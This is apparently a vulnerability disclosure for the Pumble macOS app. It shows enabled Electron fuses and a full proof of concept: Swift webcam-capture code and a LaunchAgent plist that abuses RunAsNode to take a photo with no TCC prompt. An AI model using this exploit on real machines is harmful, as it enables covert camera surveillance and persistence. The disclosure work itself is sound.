Pumble for macOS uses Network devices, Microphone and Camera TCC permissions, all of these are protected by a security mechanism "TCC" on macOS. A process that has no TCC permissions should not be able to inject code inside app's (like Pumble) processes and inherit all TCC permissions given to the app.


CAKE.com
- https://cake.com/products#pumble
- https://pumble.com/download/desktop/mac/Pumble-mac-1.4.6.dmg

run this command to check the enabled fuses:

```
kunpeeks@mac /tmp % npx @electron/fuses read --app /Applications/Pumble.app 
Analyzing app: Pumble.app
Fuse Version: v1
  RunAsNode is Enabled
  EnableCookieEncryption is Disabled
  EnableNodeOptionsEnvironmentVariable is Enabled
  EnableNodeCliInspectArguments is Enabled
  EnableEmbeddedAsarIntegrityValidation is Disabled
  OnlyLoadAppFromAsar is Disabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
  GrantFileProtocolExtraPrivileges is Enabled
```

the dangerous node fuses `RunAsNode`, `EnableNodeOptionsEnvironmentVariable` and `EnableNodeCliInspectArguments`should be flipped (disabled) on macOS.

#### proof-of-concept

```
swiftc cam.swift -o ~/cam
```

this will take a selfie and save the file into `/tmp/selfie.jpg`.

```swift
 import Foundation
 import AppKit
 import CoreImage
 import AVFoundation

 class SelfieTaker: NSObject, AVCaptureVideoDataOutputSampleBufferDelegate {
     var session: AVCaptureSession?
     var queue: DispatchQueue?
     
     override init() {
         super.init()
         
         session = AVCaptureSession()
         queue = DispatchQueue.main
         
         do {
             let device = AVCaptureDevice.default(for: .video)
             let input = try AVCaptureDeviceInput(device: device!)
             
             if session!.canAddInput(input) {
                 session!.addInput(input)
             } else {
                 print("[+] Couldn't add input")
             }
             
             let output = AVCaptureVideoDataOutput()
             output.setSampleBufferDelegate(self, queue: queue)
             output.alwaysDiscardsLateVideoFrames = true
             
             if session!.canAddOutput(output) {
                 session!.addOutput(output)
             } else {
                 print("[+] Couldn't add output")
             }
             
             queue?.async {
                 self.session!.startRunning()
             }
         } catch {
             print("[+] Error in SelfieTaker: \(error.localizedDescription)")
         }
     }
     
     func captureOutput(_ output: AVCaptureOutput, didOutput sampleBuffer: CMSampleBuffer, from connection: AVCaptureConnection) {
         if let frame = CMSampleBufferGetImageBuffer(sampleBuffer) {
             let ciImage = CIImage(cvImageBuffer: frame)
             let context = CIContext()
             if let cgImage = context.createCGImage(ciImage, from: ciImage.extent) {
                 let nsImage = NSImage(cgImage: cgImage, size: NSSize.zero)
                 let bitmapRep = NSBitmapImageRep(data: nsImage.tiffRepresentation!)!
                 let jpgData = bitmapRep.representation(using: .jpeg, properties: [:])!
                 
                 let fileURL = URL(fileURLWithPath: "/tmp/selfie.jpg")
                 do {
                     try jpgData.write(to: fileURL)
                 } catch {
                     print("[+] Error writing selfie image: \(error.localizedDescription)")
                 }
             }
         }
     }
     
     func stopTakingSelfie() {
         session?.stopRunning()
     }
 }

 let selfieTaker = SelfieTaker()

 DispatchQueue.main.asyncAfter(deadline: .now() + 5.0) {
     selfieTaker.stopTakingSelfie()
     exit(0)
 }

 RunLoop.main.run()
```


2. create a `LaunchAgents` file as `~/Library/LaunchAgents/com.pumble.tcc.bypass.plist`, if `~/Library/LaunchAgents` doesn't exist, create one by `mkdir -p ~/Library/LaunchAgents`.


```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.pumble.tcc.bypass</string>
  <key>ProgramArguments</key>
  <array>
    <string>/Applications/Pumble.app/Contents/MacOS/Pumble</string>
    <string>-e</string>
    <string>require('child_process').exec('/Users/kunpeeks/cam')</string>
  </array>
  <key>EnvironmentVariables</key>
  <dict>
    <key>ELECTRON_RUN_AS_NODE</key>
    <string>true</string>
  </dict>
  <key>RunAtLoad</key>
  <true/>
</dict>
</plist>
```

3. run the command to execute it:
```
launchctl load ~/Library/LaunchAgents/com.pumble.tcc.bypass.plist
```


4. observe a selfie is taken without a TCC prompt.
```
open /tmp/selfie.jpg
```


